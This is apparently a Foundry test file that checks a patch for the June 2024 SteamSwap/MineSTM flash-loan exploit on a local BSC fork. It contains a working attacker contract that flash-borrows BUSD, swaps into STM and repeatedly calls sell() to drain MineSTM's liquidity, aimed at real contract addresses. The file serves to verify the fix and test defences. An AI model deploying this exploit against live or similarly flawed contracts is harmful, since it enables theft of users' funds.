// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the SteamSwap / MineSTM (June 2024) exploit.
//
// The fix (patch/fix.diff): MineSTM.sell() also reads blockTimestampLast from the pair
// and reverts if the pool's reserves were updated in the current block, so the STM
// reserve it sizes the LP burn from cannot have been moved earlier in the same
// transaction. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/MineSTM.sol) compiled with the on-chain contract's exact compiler settings;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-06-SteamSwap_exp --match-path test/SteamSwap_patch.sol -vv

interface ISSToken {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface ISSPair {
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface ISSV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface ISSRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface ISSMineSTM {
    function updateAllowance() external;
    function sell(uint256 amount) external;
}

address constant CAKE_LP = 0x2E45AEf311706e12D48552d0DaA8D9b8fb764B1C;
address constant PANCAKE_V3_POOL = 0x92b7807bF19b7DDdf89b706143896d05228f3121;
address constant PANCAKE_ROUTER = 0x0ff0eBC65deEe10ba34fd81AfB6b95527be46702;
address constant BUSD = 0x55d398326f99059fF775485246999027B3197955;
address constant STM = 0xBd0DF7D2383B1aC64afeAfdd298E640EfD9864e0;
address constant MINE_STM = 0xb7D0A1aDaFA3e9e8D8e244C20B6277Bee17a09b6;

/// The DeFiHackLabs attack from test/SteamSwap_exp.sol (which runs inline in the test
/// contract), moved into its own contract so it can run against both versions.
contract SteamSwapAttacker {
    function run() external {
        ISSPair(CAKE_LP).sync();
        uint256 amount0 = 500_000_000_000_000_000_000_000;
        ISSV3Pool(PANCAKE_V3_POOL).flash(address(this), amount0, 0, "");
    }

    function pancakeV3FlashCallback(uint256, uint256, bytes memory) external {
        ISSToken(BUSD).approve(PANCAKE_ROUTER, type(uint256).max);

        uint256 balance = ISSToken(BUSD).balanceOf(address(this));
        address[] memory path = new address[](2);
        path[0] = BUSD;
        path[1] = STM;
        ISSRouter(PANCAKE_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            balance, 0, path, address(this), 1_717_695_757
        );
        ISSMineSTM(MINE_STM).updateAllowance();
        ISSToken(STM).approve(MINE_STM, type(uint256).max);

        ISSMineSTM(MINE_STM).sell(788_457_284_784_675_531_947_146);
        ISSMineSTM(MINE_STM).sell(58_404_243_317_383_372_736_827);
        ISSMineSTM(MINE_STM).sell(4_326_240_245_732_101_684_211);
        ISSMineSTM(MINE_STM).sell(32_046_224_042_460_012_475);

        ISSToken(BUSD).transfer(PANCAKE_V3_POOL, 500_050_000_000_000_000_000_000);
    }
}

contract SteamSwapPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xb7d0a1adafa3e9e8d8e244c20b6277bee17a09b6.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 39_381_373);
        vm.label(MINE_STM, "MineSTM");
        vm.label(CAKE_LP, "Cake_LP");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(MINE_STM, code);
    }

    function _newAttacker() internal returns (SteamSwapAttacker) {
        return new SteamSwapAttacker{salt: bytes32(uint256(0x5733))}();
    }

    /// Control: the unpatched MineSTM's LP is drained into the attacker (same attack, same fork block).
    function test_vulnerable_lpDrained() public {
        uint256 lpBefore = ISSPair(CAKE_LP).balanceOf(MINE_STM);
        SteamSwapAttacker attacker = _newAttacker();
        attacker.run();
        uint256 profit = ISSToken(BUSD).balanceOf(address(attacker));
        uint256 lpAfter = ISSPair(CAKE_LP).balanceOf(MINE_STM);
        emit log_named_decimal_uint("vulnerable: attacker BUSD profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: MineSTM LP before", lpBefore, 18);
        emit log_named_decimal_uint("vulnerable: MineSTM LP after", lpAfter, 18);
        assertGt(profit, 90_000 ether, "vulnerable MineSTM should be drained");
        assertLt(lpAfter, lpBefore / 100, "vulnerable MineSTM loses ~all of its LP");
    }

    /// The patched contract: the same attack reverts in the first sell(); MineSTM keeps its LP.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 lpBefore = ISSPair(CAKE_LP).balanceOf(MINE_STM);
        (uint112 r0Before, uint112 r1Before,) = ISSPair(CAKE_LP).getReserves();
        uint256 poolBusdBefore = ISSToken(BUSD).balanceOf(PANCAKE_V3_POOL);

        SteamSwapAttacker attacker = _newAttacker();
        vm.expectRevert(bytes("MineSTM: pool moved this block"));
        attacker.run();

        uint256 lpAfter = ISSPair(CAKE_LP).balanceOf(MINE_STM);
        (uint112 r0After, uint112 r1After,) = ISSPair(CAKE_LP).getReserves();
        emit log_named_decimal_uint("patched: attacker BUSD", ISSToken(BUSD).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: MineSTM LP before", lpBefore, 18);
        emit log_named_decimal_uint("patched: MineSTM LP after", lpAfter, 18);
        assertEq(ISSToken(BUSD).balanceOf(address(attacker)), 0, "attacker gains no BUSD");
        assertEq(lpAfter, lpBefore, "MineSTM keeps all of its LP");
        assertEq(r0After, r0Before, "pool BUSD reserve untouched");
        assertEq(r1After, r1Before, "pool STM reserve untouched");
        assertEq(ISSToken(BUSD).balanceOf(PANCAKE_V3_POOL), poolBusdBefore, "flash lender untouched");
    }

    /// The patch keeps sell() working: an STM holder who bought in an earlier block can
    /// still exit at the fair spot price (half in BUSD, half back in STM).
    function test_patched_honestSellNextBlock() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(BUSD, alice, 1_000 ether);
        ISSMineSTM(MINE_STM).updateAllowance(); // public; the LP approval sell() relies on

        // Alice buys STM with 1,000 BUSD through the SteamSwap router.
        vm.startPrank(alice);
        ISSToken(BUSD).approve(PANCAKE_ROUTER, type(uint256).max);
        ISSToken(STM).approve(MINE_STM, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = BUSD;
        path[1] = STM;
        ISSRouter(PANCAKE_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            1_000 ether, 0, path, alice, block.timestamp
        );
        uint256 stm = ISSToken(STM).balanceOf(alice);
        assertGt(stm, 0, "alice bought STM");

        // Same block as her swap: the pool just moved, so sell() refuses.
        vm.expectRevert(bytes("MineSTM: pool moved this block"));
        ISSMineSTM(MINE_STM).sell(stm);
        vm.stopPrank();

        // Next block: sell() works and pays at the (unmanipulated) spot price.
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        (uint112 r0, uint112 r1,) = ISSPair(CAKE_LP).getReserves();
        uint256 lpBefore = ISSPair(CAKE_LP).balanceOf(MINE_STM);
        uint256 busdBefore = ISSToken(BUSD).balanceOf(alice);

        vm.prank(alice);
        ISSMineSTM(MINE_STM).sell(stm);

        uint256 busdOut = ISSToken(BUSD).balanceOf(alice) - busdBefore;
        uint256 stmBack = ISSToken(STM).balanceOf(alice);
        uint256 expectedBusd = stm * uint256(r0) / (2 * uint256(r1));
        emit log_named_decimal_uint("honest: STM sold", stm, 18);
        emit log_named_decimal_uint("honest: BUSD received", busdOut, 18);
        emit log_named_decimal_uint("honest: STM returned", stmBack, 18);
        emit log_named_decimal_uint("honest: MineSTM LP burned", lpBefore - ISSPair(CAKE_LP).balanceOf(MINE_STM), 18);
        assertApproxEqRel(busdOut, expectedBusd, 0.001e18, "half of the STM's spot value paid in BUSD");
        assertApproxEqRel(stmBack, stm / 2, 0.001e18, "the other half returned as STM");
        assertLt(busdOut, 1_000 ether, "no profit from buying and selling");
    }
}
